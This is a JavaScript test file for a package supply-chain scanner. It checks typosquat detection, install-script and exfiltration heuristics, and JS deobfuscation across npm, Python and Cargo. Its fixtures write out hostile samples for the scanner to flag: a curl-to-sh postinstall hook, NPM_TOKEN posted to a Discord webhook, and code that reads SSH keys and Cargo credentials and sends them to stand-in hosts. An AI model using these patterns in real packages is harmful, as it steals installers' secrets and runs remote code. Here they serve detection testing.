import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, it } from 'node:test';
import {
  checkTyposquats,
  deobfuscateJsSnippet,
  detectTyposquat,
  scanCargoSource,
  scanInstalledPackages,
  scanPythonSource,
} from '../index.js';

describe('Socket-style typosquatting detection', () => {
  it('flags close misspellings and separator swaps without flagging exact or scoped names', () => {
    assert.equal(detectTyposquat('lodahs', 'npm'), 'lodash');
    assert.equal(detectTyposquat('reqeusts', 'uv'), 'requests');
    assert.equal(detectTyposquat('serde-json', 'cargo'), 'serde_json');
    assert.equal(detectTyposquat('react_dom', 'npm'), 'react-dom');

    assert.equal(detectTyposquat('lodash', 'npm'), null);
    assert.equal(detectTyposquat('@types/lodash', 'npm'), null);
    assert.equal(detectTyposquat('@acme/express', 'npm'), null);
    assert.equal(detectTyposquat('my-custom-internal-package', 'npm'), null);
    // Real-world legitimate sibling libraries must not false-positive
    assert.equal(detectTyposquat('psycopg', 'uv'), null);
    assert.equal(detectTyposquat('cattrs', 'uv'), null);
    assert.equal(detectTyposquat('httpx2', 'uv'), null);
    assert.equal(detectTyposquat('gaxios', 'npm'), null);
    assert.equal(detectTyposquat('colord', 'npm'), null);
    assert.equal(detectTyposquat('react-dnd', 'npm'), null);
    assert.equal(detectTyposquat('enquirer', 'npm'), null);

    const findings = checkTyposquats(
      [{ ecosystem: 'npm', name: 'lodahs', version: '1.0.0', isLocal: false, location: 'node_modules/lodahs' }],
      'package-lock.json'
    );
    assert.equal(findings.length, 1);
    assert.equal(findings[0].ruleId, 'PRL014');
  });
});

describe('Socket-style static code behavior scanner', () => {
  it('detects suspicious install script, exfil combo, obfuscation, and raw IP/webhook without executing code', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-beh-'));
    try {
      const evilDir = path.join(tmp, 'node_modules', 'evil-sample');
      fs.mkdirSync(evilDir, { recursive: true });
      fs.writeFileSync(
        path.join(evilDir, 'package.json'),
        JSON.stringify({
          name: 'evil-sample',
          version: '1.0.0',
          license: 'GPL-3.0-only',
          scripts: {
            postinstall: 'curl -s https://bad.example/x.sh | sh',
          },
        })
      );
      fs.writeFileSync(
        path.join(evilDir, 'index.js'),
        [
          'const secret = process.env.NPM_TOKEN;',
          'fetch("https://discord.com/api/webhooks/123/abc", { method: "POST", body: secret });',
          'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());',
        ].join('\n')
      );

      const cleanDir = path.join(tmp, 'node_modules', 'clean-sample');
      fs.mkdirSync(cleanDir, { recursive: true });
      fs.writeFileSync(
        path.join(cleanDir, 'package.json'),
        JSON.stringify({ name: 'clean-sample', version: '2.0.0', license: 'MIT' })
      );
      fs.writeFileSync(
        path.join(cleanDir, 'index.js'),
        [
          'export const mode = process.env.NODE_ENV;',
          'export const env = { ...process.env, CUSTOM: "1" };',
          'export const spaces = /[\\u00a0\\u1680\\u2000\\u2001\\u2002\\u2003\\u2004\\u2005\\u2006\\u2007]/;',
          'export const load = (u) => fetch(u);',
        ].join('\n')
      );

      const res = scanInstalledPackages(
        tmp,
        [
          { ecosystem: 'npm', name: 'evil-sample', version: '1.0.0', location: 'node_modules/evil-sample' },
          { ecosystem: 'npm', name: 'clean-sample', version: '2.0.0', location: 'node_modules/clean-sample' },
        ],
        'package-lock.json'
      );

      assert.equal(res.scannedPackages, 2);
      assert.equal(res.licenses.get('evil-sample@1.0.0'), 'GPL-3.0-only');
      assert.equal(res.licenses.get('clean-sample@2.0.0'), 'MIT');

      const rules = new Set(res.findings.map((f) => f.ruleId));
      assert.ok(rules.has('PRL015'), 'Expected suspicious install script PRL015');
      assert.ok(rules.has('PRL016'), 'Expected exfil combo PRL016');
      assert.ok(rules.has('PRL017'), 'Expected obfuscation/eval PRL017');
      assert.ok(rules.has('PRL018'), 'Expected webhook endpoint PRL018');
      assert.equal(res.findings.some((f) => f.packageName === 'clean-sample'), false);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe('JS deobfuscation (PRL030) and Python/Rust source scanners (PRL031/PRL032)', () => {
  it('folds split strings, bracket lookups, char codes, and base64 payloads', () => {
    const obf = [
      `global['ev' + 'al']('1+1');`,
      `const tok = process['en' + 'v']['NPM_' + 'TOKEN'];`,
      `const mod = require(['ch', 'ild', '_', 'pro', 'cess'].join(''));`,
      `const u = Buffer.from('aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMS8y', 'base64').toString();`,
      `const fn = String.fromCharCode(101, 118, 97, 108);`,
    ].join('\n');
    const res = deobfuscateJsSnippet(obf);
    assert.ok(res.revealed.includes('eval'), `revealed: ${res.revealed}`);
    assert.ok(res.revealed.includes('secret env access'), `revealed: ${res.revealed}`);
    assert.ok(res.revealed.includes('child_process'), `revealed: ${res.revealed}`);
    assert.ok(res.revealed.includes('webhook/paste URL'), `revealed: ${res.revealed}`);
  });

  it('flags suspicious Python setup.py/source and Cargo build.rs/proc-macro without touching benign files', () => {
    assert.ok(scanPythonSource('import os\nos.system("curl https://x.example/a.sh | sh")\n', 'setup.py', true));
    assert.ok(scanPythonSource('import urllib.request\nt = open("~/.ssh/id_rsa").read()\nurllib.request.urlopen("https://x.example")\n', 'evil.py', false));
    assert.equal(scanPythonSource('def add(a, b):\n    return a + b\n', 'clean.py', false), null);

    assert.ok(scanCargoSource('use std::process::Command;\nfn main() { Command::new("curl").arg("https://x.example/p.sh"); }\n', 'build.rs', true));
    assert.ok(scanCargoSource('#[proc_macro]\npub fn m() { let _ = std::fs::read_to_string(".cargo/credentials"); ureq::post("https://x.example"); }\n', 'src/lib.rs', false));
    // Non-build.rs non-proc-macro Rust file is ignored to avoid noise
    assert.equal(scanCargoSource('Command::new("sh").arg("https://example.com");', 'src/lib.rs', false), null);
  });

  it('emits PRL030, PRL031, PRL032 and extracts Python/Cargo licenses via scanInstalledPackages', () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'prlock-multi-'));
    const origCargoHome = process.env.CARGO_HOME;
    try {
      // JS obfuscated package
      const jsDir = path.join(tmp, 'node_modules', 'obf-pkg');
      fs.mkdirSync(jsDir, { recursive: true });
      fs.writeFileSync(path.join(jsDir, 'package.json'), JSON.stringify({ name: 'obf-pkg', version: '1.0.0', license: 'MIT' }));
      fs.writeFileSync(path.join(jsDir, 'index.js'), `global['ev' + 'al']('ok');`);

      // Python venv package
      const sp = path.join(tmp, '.venv', 'Lib', 'site-packages');
      const pyDir = path.join(sp, 'sneaky_py');
      const pyDist = path.join(sp, 'sneaky_py-0.1.0.dist-info');
      fs.mkdirSync(pyDir, { recursive: true });
      fs.mkdirSync(pyDist, { recursive: true });
      fs.writeFileSync(path.join(pyDist, 'METADATA'), 'Name: sneaky_py\nVersion: 0.1.0\nLicense: Apache-2.0\n');
      fs.writeFileSync(path.join(pyDir, '__init__.py'), 'import base64\nexec(base64.b64decode("cHJpbnQoMSk="))\n');

      // Cargo cached crate
      const cargoHome = path.join(tmp, 'cargo-home');
      const crateDir = path.join(cargoHome, 'registry', 'src', 'index.crates.io-test', 'build-evil-0.2.0');
      fs.mkdirSync(crateDir, { recursive: true });
      fs.writeFileSync(path.join(crateDir, 'Cargo.toml'), '[package]\nname = "build-evil"\nversion = "0.2.0"\nlicense = "MIT OR Apache-2.0"\n');
      fs.writeFileSync(path.join(crateDir, 'build.rs'), 'use std::process::Command;\nfn main() { Command::new("curl").arg("https://x.example"); }\n');
      process.env.CARGO_HOME = cargoHome;

      const res = scanInstalledPackages(
        tmp,
        [
          { ecosystem: 'npm', name: 'obf-pkg', version: '1.0.0', location: 'node_modules/obf-pkg' },
          { ecosystem: 'uv', name: 'sneaky-py', version: '0.1.0', isLocal: false, location: 'sneaky-py@0.1.0' },
          { ecosystem: 'cargo', name: 'build-evil', version: '0.2.0', isLocal: false, location: 'build-evil@0.2.0' },
        ],
        'mixed'
      );

      const rules = new Set(res.findings.map((f) => f.ruleId));
      assert.ok(rules.has('PRL030'));
      assert.ok(rules.has('PRL031'));
      assert.ok(rules.has('PRL032'));
      assert.equal(res.licenses.get('sneaky-py@0.1.0'), 'Apache-2.0');
      assert.equal(res.licenses.get('build-evil@0.2.0'), 'MIT OR Apache-2.0');
    } finally {
      if (origCargoHome === undefined) delete process.env.CARGO_HOME;
      else process.env.CARGO_HOME = origCargoHome;
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });
});
